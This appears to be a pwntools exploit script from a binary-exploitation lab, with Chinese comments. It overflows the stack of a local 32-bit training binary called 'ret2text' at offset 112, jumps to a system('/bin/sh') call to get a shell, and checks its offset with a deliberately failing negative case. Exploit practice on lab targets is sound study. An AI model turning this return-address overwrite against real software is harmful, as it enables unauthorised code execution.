#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, context, p32, process

context(arch="i386", os="linux", log_level="info")

BIN = "/root/lab2/targets/ex2a/ret2text"
OFFSET = 112  # gdb 实测 (ebp+4)-eax = 112，见 02_offset.sh

elf = ELF(BIN, checksec=False)
binsh = 0x8048763
secure = elf.symbols["secure"]

SKIP_RAND = 0x3D
target = secure + SKIP_RAND

expect = b"\xc7\x04\x24" + p32(binsh)
actual = elf.read(target, len(expect))
if actual != expect:
    raise SystemExit(
        f"地址校验失败：{target:#x} 处为 {actual.hex()}，期望 {expect.hex()}"
    )
print(f"[*] /bin/sh      @ {binsh:#x}")
print(f"[*] secure()     @ {secure:#x}")
print(f"[*] 跳过 rand 校验 @ {target:#x}  (机器码校验通过)")
print(f"[*] offset       = {OFFSET}")


def run(padding: int, target_addr: int, marker: bytes) -> bytes:
    p = process(BIN)
    p.recvuntil(b"anything?\n")
    p.sendline(b"A" * padding + p32(target_addr))
    p.sendline(b"echo " + marker + b"_$((40+2))")
    p.sendline(b"id")
    p.sendline(b"exit")
    out = p.recvall(timeout=5)
    p.close()
    return out


def main() -> int:
    print("\n[+] 正例：offset=112，跳转到 system 调用处")
    good = run(OFFSET, target, b"RET2TEXT_PWNED")
    print(good.decode("utf-8", "replace"))
    ok = b"RET2TEXT_PWNED_42" in good

    print("[-] 负例：offset=116（返回地址故意错位 4 字节）")
    bad = run(OFFSET + 4, target, b"RET2TEXT_PWNED")
    crashed = b"RET2TEXT_PWNED_42" not in bad
    print(f"    未拿到 shell = {crashed}（预期 True，说明 112 才是正确偏移）")

    print("\n==== 结论 ====")
    print(f"正例拿到 shell : {ok}")
    print(f"负例失败       : {crashed}")
    if ok and crashed:
        print("RESULT: PASS —— offset=112、目标 0x804863a 均正确")
        return 0
    print("RESULT: FAIL")
    return 1


if __name__ == "__main__":
    sys.exit(main())
